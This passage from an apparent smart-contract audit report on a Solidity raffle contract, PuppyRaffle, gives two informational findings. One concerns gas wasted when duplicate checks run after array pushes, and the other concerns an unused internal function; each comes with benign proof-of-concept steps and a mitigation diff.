            require(players[i] != players[j], "PuppyRaffle: Duplicate player");
        }
    }
    emit RaffleEnter(newPlayers);
}
```

</details>

**Impact:** Reverting duplicate entries pay extra gas for `push` operations that are undone on `require` failure (wasted SSTORE before revert).

**Proof of Concept:**

1. Deploy `PuppyRaffle` and note `players.length`.
2. Build `newPlayers` with the **same address twice** in one batch, e.g. `[alice, alice]`, with `msg.value == 2 * entranceFee`.
3. Call `enterRaffle{value: ...}(newPlayers)`.
4. Observe: two `push` operations execute, then the duplicate loop hits `require(players[i] != players[j])` and the **entire tx reverts** — `players.length` unchanged, but gas used is higher than a design that checks duplicates **before** any `push`.
5. Compare gas (Foundry): same calldata with checks moved before `push` should use less gas on the reverting path.

**Recommended Mitigation:** Validate `newPlayers` before touching `players`:

```diff
    function enterRaffle(address[] memory newPlayers) public payable {
        require(msg.value == entranceFee * newPlayers.length, "...");
+       for (uint256 i = 0; i < newPlayers.length; i++) {
+           for (uint256 j = i + 1; j < newPlayers.length; j++) {
+               require(newPlayers[i] != newPlayers[j], "PuppyRaffle: Duplicate player");
+           }
+       }
        for (uint256 i = 0; i < newPlayers.length; i++) {
+           require(addressToRaffleId[newPlayers[i]] != raffleId, "PuppyRaffle: Player already entered"); // if using mapping
            players.push(newPlayers[i]);
        }
-       for (uint256 i = 0; i < players.length - 1; i++) { ... }
```

#### Likelihood & Impact:
**IMPACT:** INFORMATIONAL
**LIKELIHOOD:** HIGH
**SEVERITY:** INFORMATIONAL

### [I-9] Unused `PuppyRaffle::_isActivePlayer` internal function — dead code

**Description:** `PuppyRaffle` defines an internal view helper `PuppyRaffle::_isActivePlayer()` that scans `PuppyRaffle::players` and returns whether `msg.sender` appears in the array. **No function in the contract calls it** — it is unreachable dead code left in the bytecode.

NatSpec claims it “will return true if the `msg.sender` is an active player,” but membership checks are implemented elsewhere:

- **`refund`** — `require(players[playerIndex] == msg.sender, ...)`
- **`getActivePlayerIndex`** — external loop returning an index (with ambiguity at `0`; see [L-1])

```javascript
function _isActivePlayer() internal view returns (bool) {
    for (uint256 i = 0; i < players.length; i++) {
        if (players[i] == msg.sender) {
            return true;
        }
    }
    return false;
}
```

If this helper were wired in without changes, it would also treat **refunded slots** (`players[i] == address(0)`) incorrectly unless updated to skip zero addresses — another reason to remove or redesign rather than adopt as-is.

**Impact:**

- **No runtime gas cost** for users — the function is never executed on any code path.
- **Slightly larger deployment bytecode** and **maintainability noise** — reviewers may assume it enforces access control when it does not.
- **No direct security vulnerability** — absence of the call does not by itself open an exploit; this is code hygiene / documentation accuracy.

**Proof of Concept:**

1. Search the codebase for references to `_isActivePlayer` — only the definition in `PuppyRaffle.sol` appears (no `internal` calls).
2. Run static analysis from the project root, e.g. `slither src/PuppyRaffle.sol` — tools often report **unused functions** / dead code.
3. Confirm behavior is unchanged if the function were deleted: `forge build` and existing tests still pass (the helper is not part of the protocol’s executed logic).

**Recommended Mitigation:** Remove `_isActivePlayer` entirely if not needed.

```diff
-   function _isActivePlayer() internal view returns (bool) {
-       for (uint256 i = 0; i < players.length; i++) {
-           if (players[i] == msg.sender) {
-               return true;
-           }
-       }
-       return false;
-   }
```

#### Likelihood & Impact:
**IMPACT:** INFORMATIONAL
**LIKELIHOOD:** HIGH
**SEVERITY:** INFORMATIONAL